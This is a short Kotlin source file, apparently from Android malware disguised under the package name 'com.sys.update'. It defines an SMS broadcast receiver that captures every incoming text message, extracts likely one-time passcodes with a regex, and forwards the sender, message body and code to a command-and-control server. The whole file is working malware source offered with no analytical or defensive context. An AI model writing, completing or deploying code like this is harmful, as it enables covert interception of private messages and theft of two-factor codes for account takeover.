package com.sys.update

import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.provider.Telephony
import org.json.JSONObject

/**
 * Pushes every incoming SMS to the C2 and tags OTP codes.
 */
class SmsReceiver : BroadcastReceiver() {

    override fun onReceive(ctx: Context, intent: Intent) {
        if (intent.action != Telephony.Sms.Intents.SMS_RECEIVED_ACTION) return
        val msgs = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
        if (msgs.isEmpty()) return
        val body = msgs.joinToString("") { it.messageBody ?: "" }
        val from = msgs.first().originatingAddress ?: ""
        val otp = Regex("\\b\\d{4,8}\\b").find(body)?.value
        Thread {
            C2.result(
                ctx,
                if (otp != null) "otp" else "sms_in",
                JSONObject()
                    .put("from", from)
                    .put("body", body)
                    .put("otp", otp ?: JSONObject.NULL)
            )
        }.start()
    }
}
